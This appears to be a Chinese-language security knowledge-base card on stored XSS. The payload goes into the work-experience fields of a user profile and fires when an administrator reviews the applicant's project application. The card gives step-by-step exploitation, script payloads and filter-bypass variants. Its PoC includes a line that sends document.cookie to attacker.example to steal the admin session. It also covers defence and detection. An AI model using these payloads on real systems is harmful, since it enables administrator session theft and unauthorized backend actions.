---
id: web-generic-xss-profile-workexperience-admin-review-stored
title: 个人资料工作经历字段未编码：管理员审核项目申请查看申请人信息时触发存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: stored-xss-profile-work-experience-admin-review
tags:
- xss
- stored-xss
- blind-xss
- admin-panel
- profile
- cookie-theft
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:22:16+08:00'
  notes: 已对照原文与11张图核对：图02 个人信息-工作经历编辑入口；图03 单位名称/工作室/职位/职称/工作业绩五字段填入 <script>alert(1..5)</script>；图04 保存后页面弹窗证明存储与渲染均未编码；与卡片描述一致。dedup 复核：与 web-generic-xss-admin-blind-stored-registration（注册字段→后台用户列表）注入点与受害者页面不同，非同链。未验证点：管理员审核项目申请时查看申请人资料并触发 XSS 仅原文文字说明，无管理员侧截图与 Cookie 外带实证，卡片已标 confidence=medium 且将该点写入限制。
url: /docs/web/generic/xss/web-generic-xss-profile-workexperience-admin-review-stored/
draft: false
kb_aliases:
- 工作经历存储型 XSS
- 个人信息存储型 XSS
- 审核资料打管理员
- 注册后资料盲打 XSS
- 项目管理平台存储型 XSS
---

## 一句话结论

可注册的业务平台允许用户编辑个人资料，其中「工作经历」的单位名称、工作室、职位、职称、工作业绩等多个自由文本字段入库前未过滤、后台管理员审核项目申请查看申请者资料时又原样渲染，攻击者把自己的资料填成 `<script>alert(1)</script>` 等载荷，管理员打开该申请人的资料页即触发存储型 XSS，可进一步窃取管理员会话或以其身份操作后台。

## 原理

- 存储型 XSS 成立需要两个环节同时缺失：写入时未做过滤/HTML 编码，读取渲染时也未做 HTML 实体编码。本例中注册账号后可在「个人信息-工作经历」中编辑多个自由文本字段（单位名称、工作室、职位、职称、工作业绩），服务端原样入库；渲染个人资料时直接输出到 HTML 页面，保存后刷新即可看到 `alert` 弹窗，证明存储与渲染均未转义。
- 攻击者视角的放大条件是业务上的「申请人资料会被管理员查看」：平台的项目申请/审核流程中，管理员需要打开申请人的个人信息页确认其工作经历等资质，这一访问行为把原本只影响自己的输出点变成了面向高权限用户的盲打入口。
- 危害取决于管理员会话的保护方式：若会话 Cookie 未设 HttpOnly，可用 `document.cookie` 外带；若为 HttpOnly，可在页面上下文直接调用后台接口（如审核通过、修改配置、创建管理员）完成 CSRF 式操作，或读取页面内敏感数据外带。
- 文章只验证了用户自己查看资料时弹窗（存储与渲染未编码成立），未展示管理员侧实际触发与 Cookie 窃取；管理员审核会查看申请人资料属于平台业务流程描述，扩展到管理员会话接管需要结合实际审核页面验证，因此本卡 confidence 标为 medium。
- 与「注册字段写入后台用户列表」类盲打 XSS 的区别在注入点与受害者页面：本卡注入的是登录后才能编辑的申请者简历/工作经历字段，受害页面是管理员审核申请时打开的资料详情页，而非用户列表。

## 触发条件

- 业务平台开放注册，注册用户可编辑「个人信息/工作经历」等多字段自由文本资料。
- 资料字段入库前不做危险字符过滤，详情页渲染时也不做 HTML 实体编码（保存后自己查看即弹窗即可确认）。
- 存在管理员查看申请人资料的业务流程（项目申请、资质审核、简历筛选等），且管理员访问该资料页的会话具备高权限。
- 管理员使用的后台与前台共用同一渲染逻辑或同样缺少编码。

## 利用步骤

1. 注册普通账号并登录，进入「个人信息」编辑工作经历。
2. 在单位名称、工作室、职位、职称、工作业绩等字段分别填入测试载荷（如 `<script>alert(1)</script>`、`<script>alert(2)</script>`），保存。
3. 重新打开个人信息页验证载荷是否原样渲染并执行（页面弹窗即证明存储与输出均未编码，且可逐字段确认哪些字段未过滤）。
4. 改用具备外带能力的载荷（如外链 JS、`new Image().src='//attacker/?c='+document.cookie`，或 HttpOnly 场景下调用后台接口的脚本），提交项目申请，使自己的资料进入管理员审核队列。
5. 等待管理员审核查看申请人资料时触发载荷，从外带通道获取管理员会话 Cookie 或完成以管理员身份的操作。

## PoC

```html
<!-- 在 单位名称/工作室/职位/职称/工作业绩 字段中分别提交 -->
<script>alert(1)</script>
<script>alert(2)</script>
<script>alert(3)</script>
<script>alert(4)</script>
<script>alert(5)</script>
```

```html
<!-- 管理员侧触发后的外带载荷（示意） -->
<script>new Image().src='https://attacker.example/x?c='+encodeURIComponent(document.cookie)</script>
```

## 变体与关联

- 变体：若 `<script>` 被过滤，可尝试 `<img src=x onerror=...>`、`<svg onload=...>`、属性逃逸等；文章环境直接 `<script>` 即通过，说明无过滤。
- 变体：审核页若只展示部分字段，需针对实际展示字段投放；资料审核、简历投递、商家入驻等流程都可能形成同类盲打点。
- 关联：[[web-generic-xss-admin-blind-stored-registration]]——注册资料写入后台用户列表的盲打 XSS，注入字段与受害者页面不同（用户列表 vs 申请人资料详情）。
- 关联：[[web-generic-xss-admin-review-img-attr-breakout-charcode]]——同样在管理员审核流程触发，但该卡重点是绕过 HTML 实体编码的属性逃逸与字符码混淆。
- 关联：[[cookieshop-user-profile-stored-xss-admin-list]]——用户资料字段后台列表渲染的同类案例。
- 限制：管理员审核页若做了编码/富文本白名单，或资料页仅自己可见，则无法打到管理员。

## 检测与防御

- 防御：所有用户可控字段入库前做长度/类型校验，输出时按上下文做 HTML 实体编码（模板引擎默认转义），禁止直接拼接 HTML；富文本使用白名单过滤（如 DOMPurify/OWASP AntiSamy）。
- 防御：管理员会话 Cookie 设置 HttpOnly + Secure + SameSite；后台敏感操作加 CSRF token 与二次确认，降低 XSS 后的利用价值。
- 防御：对审核类页面启用严格 CSP（禁止内联脚本与未授权外链），并隔离前后台域名。
- 检测：用户资料字段中出现 `<script`、`onerror`、`javascript:` 等关键字；管理员账号出现异常会话 IP/UA 变化、非本人操作的后台行为；页面日志中外链请求指向非常见域名。
